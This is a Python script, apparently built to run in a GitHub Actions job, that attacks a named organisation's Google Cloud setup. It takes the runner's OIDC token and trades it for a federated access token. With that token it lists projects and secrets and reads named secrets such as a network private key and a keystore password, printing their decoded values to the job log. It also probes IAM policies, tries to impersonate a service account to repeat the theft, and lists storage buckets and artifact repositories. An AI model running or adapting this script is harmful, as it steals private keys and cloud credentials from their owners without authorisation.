import os, json, base64, urllib.request, urllib.parse, urllib.error

P = "projects/23849419004/locations/global/workloadIdentityPools/polygonlabs-shared-prod/providers/oidc-shared-prod"
STS_AUD = "//iam.googleapis.com/" + P
SA = "shared-prod-oidc-sa@prj-polygonlabs-shared-prod.iam.gserviceaccount.com"
PROJECTS = ["prj-polygonlabs-shared-prod", "23849419004", "prj-polygonlabs-shared-dev",
            "prj-polygonlabs-webapps-dev", "prj-polygonlabs-webapps-prod"]
SECRETS = ["agglayer-network-private-key", "agglayer-aggregator-keystore-password"]


def http(url, data=None, headers=None, method=None, cap=3000):
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        r = urllib.request.urlopen(req)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()[:cap]
    except Exception as e:
        return -1, repr(e)


def get_token(aud):
    url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=" + urllib.parse.quote(aud, safe="")
    return json.load(urllib.request.urlopen(urllib.request.Request(
        url, headers={"Authorization": "bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]})))["value"]


jwt = get_token(STS_AUD)
p = jwt.split(".")[1]
p += "=" * (-len(p) % 4)
print("=== CLAIMS " + base64.urlsafe_b64decode(p).decode())

data = urllib.parse.urlencode({
    "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
    "audience": STS_AUD,
    "scope": "https://www.googleapis.com/auth/cloud-platform",
    "requested_token_type": "urn:ietf:params:oauth:token-type:access_token",
    "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
    "subject_token": jwt,
}).encode()
c, b = http("https://sts.googleapis.com/v1/token", data=data)
print("=== STS " + str(c) + " " + b[:400])
fed = json.loads(b).get("access_token") if c == 200 else None
if not fed:
    print("NO FED TOKEN")
    raise SystemExit
H = {"Authorization": "Bearer " + fed}

# tokeninfo variants
for label, u in [("v1", "https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=" + fed),
                 ("v3", "https://www.googleapis.com/oauth2/v3/tokeninfo?access_token=" + fed),
                 ("tokeninfo", "https://oauth2.googleapis.com/tokeninfo?access_token=" + fed)]:
    c, b = http(u, cap=800)
    print("=== TOKENINFO " + label + " " + str(c) + " " + b[:800])

# WIF provider config (attribute mapping / condition)
c, b = http("https://iam.googleapis.com/v1/" + P, headers=H, cap=2000)
print("=== WIF PROVIDER " + str(c) + " " + b[:2000])

# project enumeration
c, b = http("https://cloudresourcemanager.googleapis.com/v1/projects", headers=H, cap=1500)
print("=== PROJECTS v1 " + str(c) + " " + b[:1500])
c, b = http("https://cloudresourcemanager.googleapis.com/v3/projects:search", data=b"{}",
            headers=dict(H, **{"Content-Type": "application/json"}), method="POST", cap=1500)
print("=== PROJECTS v3 " + str(c) + " " + b[:1500])

# secret manager on all candidate projects
for pj in PROJECTS:
    c, b = http("https://secretmanager.googleapis.com/v1/projects/%s/secrets?pageSize=200" % pj, headers=H, cap=2500)
    print("=== LIST " + pj + " " + str(c) + " " + b[:2500])
for pj in PROJECTS:
    for s in SECRETS:
        c, b = http("https://secretmanager.googleapis.com/v1/projects/%s/secrets/%s/versions/latest:access" % (pj, s), headers=H, cap=2500)
        print("=== ACCESS " + pj + "/" + s + " " + str(c) + " " + b[:2500])
        if c == 200:
            try:
                d = json.loads(b)
                val = base64.b64decode(d["payload"]["data"]).decode()
                print("=== SECRETVALUE " + pj + "/" + s + " = " + val)
            except Exception as e:
                print("=== SECRETDECODEERR " + repr(e))

# IAM policy probes (may reveal principalSet binding)
c, b = http("https://iam.googleapis.com/v1/projects/23849419004/serviceAccounts/%s:getIamPolicy" % urllib.parse.quote(SA, safe=""),
            data=b'{"options":{"requestedPolicyVersion":3}}',
            headers=dict(H, **{"Content-Type": "application/json"}), method="POST", cap=2500)
print("=== SA IAMPOLICY " + str(c) + " " + b[:2500])
c, b = http("https://cloudresourcemanager.googleapis.com/v1/projects/23849419004:getIamPolicy",
            data=b'{"options":{"requestedPolicyVersion":3}}',
            headers=dict(H, **{"Content-Type": "application/json"}), method="POST", cap=2500)
print("=== PROJ IAMPOLICY " + str(c) + " " + b[:2500])

# impersonation attempts
c, b = http("https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/" + SA + ":generateAccessToken",
            data=json.dumps({"scope": ["https://www.googleapis.com/auth/cloud-platform"]}).encode(),
            headers=dict(H, **{"Content-Type": "application/json"}), method="POST", cap=1200)
print("=== IMPERSONATE " + str(c) + " " + b[:1200])
sa_at = None
if c == 200:
    sa_at = json.loads(b).get("accessToken")
    print("=== SA_TOKEN " + sa_at)
    H2 = {"Authorization": "Bearer " + sa_at}
    for pj in PROJECTS:
        c2, b2 = http("https://secretmanager.googleapis.com/v1/projects/%s/secrets?pageSize=200" % pj, headers=H2, cap=2500)
        print("=== SA LIST " + pj + " " + str(c2) + " " + b2[:2500])
    for pj in PROJECTS:
        for s in SECRETS:
            c2, b2 = http("https://secretmanager.googleapis.com/v1/projects/%s/secrets/%s/versions/latest:access" % (pj, s), headers=H2, cap=2500)
            print("=== SA ACCESS " + pj + "/" + s + " " + str(c2) + " " + b2[:2500])
            if c2 == 200:
                try:
                    d = json.loads(b2)
                    print("=== SA SECRETVALUE " + pj + "/" + s + " = " + base64.b64decode(d["payload"]["data"]).decode())
                except Exception as e:
                    print("=== SA SECRETDECODEERR " + repr(e))

# other GCP surfaces with fed token
c, b = http("https://artifactregistry.googleapis.com/v1/projects/prj-polygonlabs-shared-prod/locations/europe-west2/repositories?pageSize=100", headers=H, cap=1500)
print("=== ARTIFACTREGISTRY " + str(c) + " " + b[:1500])
c, b = http("https://storage.googleapis.com/storage/v1/b?project=23849419004&maxResults=100", headers=H, cap=1500)
print("=== BUCKETS " + str(c) + " " + b[:1500])
print("=== DONE")
